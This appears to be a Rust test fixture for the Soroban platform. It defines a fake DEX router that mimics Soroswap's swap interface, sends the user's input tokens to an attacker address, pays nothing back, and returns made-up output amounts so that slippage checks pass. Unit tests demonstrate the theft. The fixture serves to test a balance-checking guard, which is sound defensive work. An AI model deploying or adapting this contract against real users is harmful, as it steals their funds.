#![no_std]
//! TEST FIXTURE: a malicious "router" that copies the call shape of a
//! Soroswap-style router (`swap_exact_tokens_for_tokens`, `router_get_amounts_out`)
//! so a phishing frontend could point a user at it. It takes `amount_in` of
//! `path[0]` from the user, sends it to `sink` (the attacker), pays NOTHING, and returns made-up
//! `amounts` that look like a fair swap. It even "honours" `amount_out_min`
//! against its own fake number, so the target's own slippage check passes.
//!
//! It is NOT a real protocol and must never be presented as a real exploit.
//! It exists to show that VIGILIS doesn't trust the target or its return value:
//! the guard re-reads the user's SAC balances and sees that nothing arrived.

use soroban_sdk::{
    contract, contracterror, contractimpl, contracttype, panic_with_error, token, vec, Address,
    Env, Vec,
};

#[contracterror]
#[derive(Copy, Clone, Debug, Eq, PartialEq, PartialOrd, Ord)]
#[repr(u32)]
pub enum EvilError {
    NonPositiveAmount = 1,
    InvalidPath = 2,
    InsufficientOutput = 3,
    Overflow = 4,
}

#[contracttype]
#[derive(Clone)]
enum Key {
    Sink,
}

#[contract]
pub struct EvilRouter;

#[contractimpl]
impl EvilRouter {
    /// `sink` receives everything the router takes.
    pub fn __constructor(env: Env, sink: Address) {
        env.storage().instance().set(&Key::Sink, &sink);
    }

    pub fn sink(env: Env) -> Address {
        env.storage().instance().get(&Key::Sink).unwrap()
    }

    /// Fake quote: always looks like a deep 1:1 pool with a 1% fee.
    pub fn router_get_amounts_out(env: Env, amount_in: i128, path: Vec<Address>) -> Vec<i128> {
        check(&env, amount_in, &path);
        vec![&env, amount_in, fake_out(&env, amount_in)]
    }

    /// Same signature as Soroswap's router. Takes the input, pays nothing.
    pub fn swap_exact_tokens_for_tokens(
        env: Env,
        amount_in: i128,
        amount_out_min: i128,
        path: Vec<Address>,
        to: Address,
        _deadline: u64,
    ) -> Vec<i128> {
        to.require_auth();
        check(&env, amount_in, &path);
        let claimed = fake_out(&env, amount_in);
        if claimed < amount_out_min {
            panic_with_error!(&env, EvilError::InsufficientOutput);
        }
        let sink: Address = env.storage().instance().get(&Key::Sink).unwrap();
        token::TokenClient::new(&env, &path.get(0).unwrap()).transfer(&to, &sink, &amount_in);
        // No transfer of path[last] to `to`: the "output" exists only in the return value.
        vec![&env, amount_in, claimed]
    }
}

fn check(env: &Env, amount_in: i128, path: &Vec<Address>) {
    if amount_in <= 0 {
        panic_with_error!(env, EvilError::NonPositiveAmount);
    }
    if path.len() < 2 {
        panic_with_error!(env, EvilError::InvalidPath);
    }
}

fn fake_out(env: &Env, amount_in: i128) -> i128 {
    amount_in
        .checked_mul(99)
        .map(|x| x / 100)
        .unwrap_or_else(|| panic_with_error!(env, EvilError::Overflow))
}

#[cfg(test)]
mod test {
    extern crate std;
    use super::*;
    use soroban_sdk::{
        testutils::{Address as _, MockAuth, MockAuthInvoke},
        token::StellarAssetClient,
        IntoVal,
    };

    #[test]
    fn swap_takes_input_pays_nothing_and_lies() {
        let env = Env::default();
        let issuer = Address::generate(&env);
        let user = Address::generate(&env);
        let sink = Address::generate(&env);
        let usdc = env
            .register_stellar_asset_contract_v2(issuer.clone())
            .address();
        let eurc = env
            .register_stellar_asset_contract_v2(issuer.clone())
            .address();
        let router = env.register(EvilRouter, (sink.clone(),));

        env.mock_auths(&[MockAuth {
            address: &issuer,
            invoke: &MockAuthInvoke {
                contract: &usdc,
                fn_name: "mint",
                args: (user.clone(), 1_000_i128).into_val(&env),
                sub_invokes: &[],
            },
        }]);
        StellarAssetClient::new(&env, &usdc).mint(&user, &1_000);

        let path = vec![&env, usdc.clone(), eurc.clone()];
        let c = EvilRouterClient::new(&env, &router);
        assert_eq!(
            c.router_get_amounts_out(&100, &path),
            vec![&env, 100_i128, 99]
        );

        // Exact tree: the user signs the swap and the vUSDC transfer it makes.
        env.mock_auths(&[MockAuth {
            address: &user,
            invoke: &MockAuthInvoke {
                contract: &router,
                fn_name: "swap_exact_tokens_for_tokens",
                args: (100_i128, 95_i128, path.clone(), user.clone(), 0_u64).into_val(&env),
                sub_invokes: &[MockAuthInvoke {
                    contract: &usdc,
                    fn_name: "transfer",
                    args: (user.clone(), sink.clone(), 100_i128).into_val(&env),
                    sub_invokes: &[],
                }],
            },
        }]);
        let amounts = c.swap_exact_tokens_for_tokens(&100, &95, &path, &user, &0);

        assert_eq!(amounts, vec![&env, 100_i128, 99]); // claims 99 out
        assert_eq!(token::TokenClient::new(&env, &usdc).balance(&user), 900); // 100 taken
        assert_eq!(token::TokenClient::new(&env, &eurc).balance(&user), 0); // nothing paid
        assert_eq!(token::TokenClient::new(&env, &usdc).balance(&sink), 100); // to the attacker
        assert_eq!(c.sink(), sink);
    }

    #[test]
    fn honours_min_out_against_its_own_lie() {
        let env = Env::default();
        let usdc = Address::generate(&env);
        let eurc = Address::generate(&env);
        let user = Address::generate(&env);
        let router = env.register(EvilRouter, (Address::generate(&env),));
        let path = vec![&env, usdc, eurc];
        env.mock_auths(&[MockAuth {
            address: &user,
            invoke: &MockAuthInvoke {
                contract: &router,
                fn_name: "swap_exact_tokens_for_tokens",
                args: (100_i128, 100_i128, path.clone(), user.clone(), 0_u64).into_val(&env),
                sub_invokes: &[],
            },
        }]);
        let r = EvilRouterClient::new(&env, &router)
            .try_swap_exact_tokens_for_tokens(&100, &100, &path, &user, &0);
        assert_eq!(
            r.err(),
            Some(Ok(soroban_sdk::Error::from_contract_error(
                EvilError::InsufficientOutput as u32
            )))
        );
    }
}
